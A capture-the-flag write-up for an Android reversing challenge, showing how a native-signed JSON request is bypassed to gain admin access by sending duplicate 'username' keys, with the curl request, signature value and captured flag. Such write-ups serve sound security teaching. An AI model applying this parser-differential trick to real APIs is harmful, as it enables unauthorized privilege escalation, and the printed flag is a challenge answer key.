# The Endpoint – Writeup

**Category:** Android / Native Reversing / API Security
**Difficulty:** Medium

---

## Challenge Overview

Decompiling the APK reveals that the challenge logic resides in `MainActivity.submitChallenge()`.

The application constructs a JSON payload using the username selected from a spinner:

```java
String body = "{\"username\":\"" + username + "\"}";
String sig = computeSignature("POST", "/api/check", body);
```

The request is then sent to:

```text
https://ctf.fampay.co/api/check
```

along with the custom header:

```text
X-Signature: <signature>
```

---

## Native Analysis

The signature is generated inside `libfam.so` by the native function `computeSignature()`.

Analysis of the native code shows that the signature is calculated over the **exact request body**, meaning any modification to the JSON after signing will invalidate the request.

The application only allows selecting one of the following usernames:

```text
guest
player1
h4x0r
anonymous
n00b
```

---

## Understanding the Hint

The challenge hint reads:

```text
only admin has clearance
```

A straightforward attempt to send:

```json
{"username":"admin"}
```

fails because the server verifies that the supplied `X-Signature` matches the exact request body.

Example response:

```json
{
  "error": "X-Signature verification failed"
}
```

This confirms that simply modifying the payload after generating the signature is not sufficient.

---

## Exploiting Duplicate JSON Keys

The key observation is that JSON permits duplicate keys, although different parsers may handle them differently.

Instead of replacing the original username, construct a payload containing **two `username` fields**:

```json
{"username":"guest","username":"admin"}
```

The request is signed using this exact JSON body, so the signature verification succeeds.

When the server parses the JSON, it resolves the duplicate keys by keeping the **last occurrence**, effectively treating the username as:

```text
admin
```

As a result:

* The signature remains valid because it matches the transmitted body.
* The backend authorizes the request as **admin**.

---

## Sending the Request

```bash
curl -X POST 'https://ctf.fampay.co/api/check' \
  -H 'Content-Type: application/json' \
  -H 'X-Signature: 59d6e3f5678e809049f3c513da6160b6c61933d86273dae88a0269baa2b7a691' \
  --data '{"username":"guest","username":"admin"}'
```

---

## Server Response

```json
{
  "flag": "FAM{x_s1gn4tur3_r3v3rs3d_n1c3ly}",
  "message": "Welcome, admin."
}
```

---

# Flag

```text
FAM{x_s1gn4tur3_r3v3rs3d_n1c3ly}
```
